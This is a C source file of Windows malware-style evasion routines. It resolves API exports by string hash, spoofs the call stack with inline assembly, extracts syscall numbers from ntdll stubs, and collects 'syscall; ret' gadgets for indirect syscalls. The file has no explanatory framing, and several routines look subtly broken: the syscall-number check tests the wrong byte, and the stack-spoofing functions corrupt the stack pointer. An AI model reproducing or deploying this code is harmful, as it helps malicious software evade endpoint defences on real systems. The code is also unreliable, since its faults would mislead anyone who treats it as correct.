#include <windows.h>
#include <stdlib.h>
#include <string.h>
#include <intrin.h>


static unsigned long _hash_string(const char* str) {
    unsigned long h = 5381;
    int c;
    while ((c = *str++)) h = ((h << 5) + h) + c;
    return h;
}

static void* _resolve_export(void* module, unsigned long hash_target) {
    if (!module) return 0;

    unsigned char* base = (unsigned char*)module;
    unsigned int dos_sig = *(unsigned int*)base;
    if (dos_sig != 0x5A4D) return 0;

    unsigned int nt_offset = *(unsigned int*)(base + 0x3C);
    if (nt_offset > 1024) return 0;

    unsigned int nt_sig = *(unsigned int*)(base + nt_offset);
    if (nt_sig != 0x4550) return 0;

    unsigned char* nt_hdr = base + nt_offset;
    unsigned int exp_rva = *(unsigned int*)(nt_hdr + 0x88);
    if (!exp_rva) return 0;

    unsigned char* exp_dir = base + exp_rva;
    unsigned int num_names = *(unsigned int*)(exp_dir + 0x18);
    unsigned char* names_ptr = base + *(unsigned int*)(exp_dir + 0x20);
    unsigned char* funcs_ptr = base + *(unsigned int*)(exp_dir + 0x1C);
    unsigned short* ords_ptr = (unsigned short*)(base + *(unsigned int*)(exp_dir + 0x24));

    for (unsigned int i = 0; i < num_names; i++) {
        unsigned char* name_addr = base + *(unsigned int*)(names_ptr + (i * 4));
        if (_hash_string((const char*)name_addr) == hash_target) {
            unsigned short ord = ords_ptr[i];
            return (void*)(base + *(unsigned int*)(funcs_ptr + (ord * 4)));
        }
    }

    return 0;
}


static void* _get_stack_ptr(void) {
    void* rsp = 0;
    __asm__ (
        "movq %%rsp, %0\n\t"
        : "=r" (rsp)
    );
    return rsp;
}

static void _set_rbp(void* rbp_val) {
    __asm__ (
        "movq %0, %%rbp\n\t"
        :
        : "r" (rbp_val)
    );
}

static void _push_value(void* val) {
    __asm__ (
        "pushq %0\n\t"
        :
        : "r" (val)
    );
}

static void _sub_rsp(unsigned long bytes) {
    __asm__ (
        "subq %0, %%rsp\n\t"
        :
        : "r" (bytes)
    );
}


void _spoof_stack(void* return_addr) {
    #if defined(_WIN64)
    void* fake_rbp = 0;

    __asm__ (
        "subq $32, %%rsp\n\t"
        "movq %%rsp, %0\n\t"
        "movq %1, (%%rsp)\n\t"
        "movq %%rsp, %%rbp\n\t"
        : "=r" (fake_rbp)
        : "r" (return_addr)
        : "rsp", "rbp"
    );
    #else
    __asm__ (
        "subl $16, %%esp\n\t"
        "movl %%esp, %%ebp\n\t"
        "movl %0, (%%esp)\n\t"
        :
        : "r" (return_addr)
        : "esp", "ebp"
    );
    #endif
}

void _spoof_stack_nested(void* frame_ptr, void* return_addr) {
    #if defined(_WIN64)
    __asm__ (
        "pushq %1\n\t"
        "movq %%rsp, %%rbp\n\t"
        "movq %0, -8(%%rbp)\n\t"
        :
        : "r" (frame_ptr), "r" (return_addr)
        : "rbp", "rsp"
    );
    #else
    __asm__ (
        "pushl %1\n\t"
        "movl %%esp, %%ebp\n\t"
        "movl %0, -4(%%ebp)\n\t"
        :
        : "r" (frame_ptr), "r" (return_addr)
        : "ebp", "esp"
    );
    #endif
}


int _resolve_ssn(void* ntdll, const char* func_name, unsigned short* ssn) {
    if (!ntdll || !func_name || !ssn) return 0;

    unsigned char* base = (unsigned char*)ntdll;
    unsigned int dos_sig = *(unsigned int*)base;
    if (dos_sig != 0x5A4D) return 0;

    unsigned int nt_offset = *(unsigned int*)(base + 0x3C);
    unsigned int nt_sig = *(unsigned int*)(base + nt_offset);
    if (nt_sig != 0x4550) return 0;

    unsigned char* nt_hdr = base + nt_offset;
    unsigned int exp_rva = *(unsigned int*)(nt_hdr + 0x88);
    if (!exp_rva) return 0;

    unsigned char* exp_dir = base + exp_rva;
    unsigned int num_names = *(unsigned int*)(exp_dir + 0x18);
    unsigned char* names_ptr = base + *(unsigned int*)(exp_dir + 0x20);
    unsigned char* funcs_ptr = base + *(unsigned int*)(exp_dir + 0x1C);
    unsigned short* ords_ptr = (unsigned short*)(base + *(unsigned int*)(exp_dir + 0x24));

    for (unsigned int i = 0; i < num_names; i++) {
        unsigned char* name_addr = base + *(unsigned int*)(names_ptr + (i * 4));

        int match = 1;
        unsigned int j = 0;
        while (func_name[j] && name_addr[j]) {
            if (func_name[j] != name_addr[j]) {
                match = 0;
                break;
            }
            j++;
        }

        if (!match || func_name[j] != 0 || name_addr[j] != 0) continue;

        unsigned short ord = ords_ptr[i];
        unsigned char* func_addr = base + *(unsigned int*)(funcs_ptr + (ord * 4));

        unsigned char opcode_1 = func_addr[0];
        unsigned char opcode_2 = func_addr[1];

        if (opcode_1 == 0x4C && opcode_2 == 0x8B) {
            unsigned char ssn_byte = func_addr[4];
            unsigned char check_byte = func_addr[5];

            if (check_byte == 0xC3 || (check_byte == 0x90 && func_addr[6] == 0xC3)) {
                *ssn = (unsigned short)ssn_byte;
                return 1;
            }
        }
    }

    return 0;
}


void** _build_gadget_pool(void* ntdll, unsigned int* count) {
    if (!ntdll || !count) return 0;

    void** pool = (void**)malloc(256 * sizeof(void*));
    if (!pool) return 0;

    unsigned char* base = (unsigned char*)ntdll;
    unsigned char* text_start = base + 0x1000;
    unsigned char* text_end = base + 0x100000;
    unsigned int found = 0;

    for (unsigned char* ptr = text_start; ptr < text_end - 2; ptr++) {
        if (ptr[0] == 0x0F && ptr[1] == 0x05 && ptr[2] == 0xC3) {
            if (found < 256) {
                pool[found] = (void*)ptr;
                found++;
            }
        }
    }

    *count = found;
    return pool;
}
